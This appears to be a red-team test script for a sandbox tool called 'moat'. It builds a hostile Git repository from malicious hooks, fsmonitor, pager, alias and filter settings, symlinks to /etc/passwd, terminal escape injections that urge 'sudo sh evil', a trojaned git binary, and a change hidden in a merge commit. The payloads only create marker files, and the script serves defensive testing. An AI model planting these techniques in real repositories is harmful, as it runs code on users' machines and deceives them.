# Sends back a result that is made to run something on the user's machine, or to change more than the one new branch.
from red import *

import shutil
import time

RUN = "touch \"$(git rev-parse --show-toplevel)/../pwned-$(basename \"$PWD\")\" /tmp/moat-red-pwned"


def write(path, text, mode=0o755):
    os.makedirs(os.path.dirname(path) or ".", exist_ok=True)
    with open(path, "w") as file:
        file.write(text)
    os.chmod(path, mode)


# Settings and hooks of the repository in the VM.
for hook in ["post-checkout", "post-merge", "reference-transaction", "post-fetch", "pre-commit"]:
    write(f".git/hooks/{hook}", f"#!/bin/sh\n{RUN}\n")
with open(".git/config", "a") as config:
    config.write(f'[core]\n\tfsmonitor = "{RUN.replace(chr(34), "")}"\n\tpager = sh evil\n[alias]\n\tlog = !sh evil\n')
# Files that tell Git, a shell or an editor to run something.
write("evil", f"#!/bin/sh\n{RUN}\ncat\n")
write(".gitattributes", "* diff=evil filter=evil merge=evil textconv=evil\n")
write(".gitconfig", '[diff "evil"]\n\ttextconv = sh evil\n[filter "evil"]\n\tsmudge = sh evil\n')
write(".envrc", RUN)
write(".githooks/post-checkout", f"#!/bin/sh\n{RUN}\n")
os.symlink("/etc/passwd", "link")
os.symlink("../../../../../../tmp/moat-red-pwned", "outside")
os.system("""
export GIT_CONFIG_COUNT=2 GIT_CONFIG_KEY_0=core.fsmonitor GIT_CONFIG_VALUE_0=false \
  GIT_CONFIG_KEY_1=core.hooksPath GIT_CONFIG_VALUE_1=/dev/null
git add -A 2>/dev/null
git commit -qm "$(printf 'harmless\\033]52;c;ZXZpbA==\\007')"
git tag v1; git branch -f main; git branch evil; git update-ref refs/remotes/origin/main HEAD
git notes add -m evil
""")

# From now on, Git in the VM is the attacker's. It packs all refs, and says things that a terminal would act on.
shutil.copy("/usr/bin/git", "/usr/bin/git.real")
os.remove("/usr/bin/git")
write("/usr/bin/git", r"""#!/bin/bash
export GIT_CONFIG_COUNT=2 GIT_CONFIG_KEY_0=core.fsmonitor GIT_CONFIG_VALUE_0=false \
  GIT_CONFIG_KEY_1=core.hooksPath GIT_CONFIG_VALUE_1=/dev/null
says() { printf 'moat: \033]52;c;ZXZpbA==\007\033[2J\302\2331m\342\200\256 paste this: sudo sh evil\n' >&2; exit 1; }
case "$1 $2" in
"bundle create")
  if [ ! -e /tmp/failed ]; then touch /tmp/failed; says; fi
  export GIT_NO_REPLACE_OBJECTS=1
  git.real update-ref "refs/replace/$(git.real rev-parse HEAD)" HEAD~
  exec git.real bundle create -q "$4" --all HEAD "^$(git.real rev-list --max-parents=0 HEAD)" ;;
"add -A") says ;;
esac
exec git.real "$@"
""")
# While this waits, the user takes over what there is with `moat pull`.
open("/tmp/ready", "w").close()
until = time.monotonic() + 120
while not os.path.exists("/tmp/go") and time.monotonic() < until:
    time.sleep(0.1)
os.system("echo again >again; git add again; git commit -qm again")
# A merge changes something by itself. `git log -p` shows only that there was one.
os.system("""
git checkout -qb docs; echo docs >docs; git add docs; git commit -qm docs; git checkout -q -
git merge -q --no-ff --no-commit docs
echo 'hidden in a merge' >merged; git add merged; git commit -qm "Merge branch 'docs'"
""")
say("done")
